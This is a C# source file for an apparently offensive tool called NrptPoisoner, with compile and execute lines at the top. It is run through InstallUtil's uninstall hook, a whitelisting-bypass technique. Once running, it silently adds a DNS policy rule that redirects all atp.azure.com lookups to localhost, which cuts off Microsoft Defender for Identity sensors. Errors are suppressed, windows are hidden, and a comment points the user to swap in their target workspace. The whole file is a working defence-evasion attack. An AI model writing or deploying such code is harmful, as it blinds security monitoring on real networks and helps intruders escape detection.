// NrptPoisoner.cs
// Compile: csc /target:library /out:NrptPoisoner.dll NrptPoisoner.cs
// Execute: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U NrptPoisoner.dll

using System;
using System.Configuration.Install;
using System.Runtime.InteropServices;
using Microsoft.Win32;

[System.ComponentModel.RunInstaller(true)]
public class NrptPoisoner : Installer
{
    // Registry path for NRPT rules
    private const string NRPT_PATH = @"SYSTEM\CurrentControlSet\Services\DnsCache\Parameters\DnsPolicyConfig";
    
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        try
        {
            AddNrptRule();
            RefreshDnsClient();
        }
        catch (Exception ex)
        {
            // Silent fail
        }
    }

    private void AddNrptRule()
    {
        // Generate a random GUID for the rule
        string ruleGuid = "{" + Guid.NewGuid().ToString().ToUpper() + "}";
        
        // Create the NRPT rule key
        using (RegistryKey baseKey = Registry.LocalMachine.OpenSubKey(NRPT_PATH, true))
        {
            if (baseKey == null)
            {
                // Create the DnsPolicyConfig key if it doesn't exist
                using (RegistryKey dnsCache = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Services\DnsCache\Parameters", true))
                {
                    dnsCache.CreateSubKey("DnsPolicyConfig");
                }
            }
        }

        using (RegistryKey nrptKey = Registry.LocalMachine.OpenSubKey(NRPT_PATH, true))
        {
            using (RegistryKey ruleKey = nrptKey.CreateSubKey(ruleGuid))
            {
                // Target: MDI sensor API endpoint
                // Change "redbear96" to your target workspace name
                string[] namespaces = new string[] { 
                    ".atp.azure.com",           // All MDI endpoints
                    // Or be more specific:
                    // "redbear96sensorapi.atp.azure.com"  
                };
                
                // Redirect to localhost (DNS blackhole)
                string[] nameServers = new string[] { "127.0.0.1" };
                
                // Set required values
                ruleKey.SetValue("Name", namespaces, RegistryValueKind.MultiString);
                ruleKey.SetValue("GenericDNSServers", nameServers, RegistryValueKind.MultiString);
                ruleKey.SetValue("ConfigOptions", 0x8, RegistryValueKind.DWord);  // Use custom DNS
                ruleKey.SetValue("Version", 0x2, RegistryValueKind.DWord);
            }
        }
    }

    private void RefreshDnsClient()
    {
        // Force DNS client to reload configuration
        try
        {
            // Method 1: Service control
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            {
                FileName = "sc.exe",
                Arguments = "control DnsCache paramchange",
                CreateNoWindow = true,
                UseShellExecute = false,
                WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden
            });

            // Method 2: Clear DNS cache
            // System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            // {
            //     FileName = "ipconfig.exe",
            //     Arguments = "/flushdns",
            //     CreateNoWindow = true,
            //     UseShellExecute = false,
            //     WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden
            // });
        }
        catch { }
    }
}